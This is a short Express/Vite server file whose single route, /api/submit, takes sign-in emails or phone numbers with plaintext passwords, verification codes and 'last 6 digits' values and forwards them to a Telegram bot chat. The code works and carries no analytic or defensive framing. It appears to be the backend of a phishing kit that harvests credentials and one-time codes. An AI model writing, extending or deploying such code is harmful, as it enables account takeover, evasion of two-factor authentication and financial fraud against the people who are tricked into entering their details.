import express from "express";
import { createServer as createViteServer } from "vite";
import dotenv from "dotenv";
import fetch from "node-fetch";

dotenv.config();

async function startServer() {
  const app = express();
  const PORT = 3000;

  app.use(express.json());

  // API Route to send data to Telegram
  app.post("/api/submit", async (req, res) => {
    const { type, data } = req.body;
    const token = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!token || !chatId) {
      console.error("Missing Telegram configuration");
      return res.status(500).json({ error: "Server configuration error" });
    }

    let message = `🔔 *New Submission*\n\n`;
    message += `*Type:* ${type}\n`;
    
    if (type === 'signin') {
      message += `*Email/Mobile:* ${data.email}\n`;
      message += `*Password:* ${data.password}\n`;
    } else if (type === 'verification') {
      message += `*Code:* ${data.code}\n`;
    } else if (type === 'validation') {
      message += `*Last 6 Digits:* ${data.digits}\n`;
    }

    try {
      const telegramUrl = `https://api.telegram.org/bot${token}/sendMessage`;
      const response = await fetch(telegramUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: chatId,
          text: message,
          parse_mode: 'Markdown'
        })
      });

      if (!response.ok) {
        throw new Error('Telegram API error');
      }

      res.json({ success: true });
    } catch (error) {
      console.error("Error sending to Telegram:", error);
      res.status(500).json({ error: "Failed to send notification" });
    }
  });

  // Vite middleware for development
  if (process.env.NODE_ENV !== "production") {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: "spa",
    });
    app.use(vite.middlewares);
  } else {
    app.use(express.static("dist"));
  }

  app.listen(PORT, "0.0.0.0", () => {
    console.log(`Server running on http://localhost:${PORT}`);
  });
}

startServer();
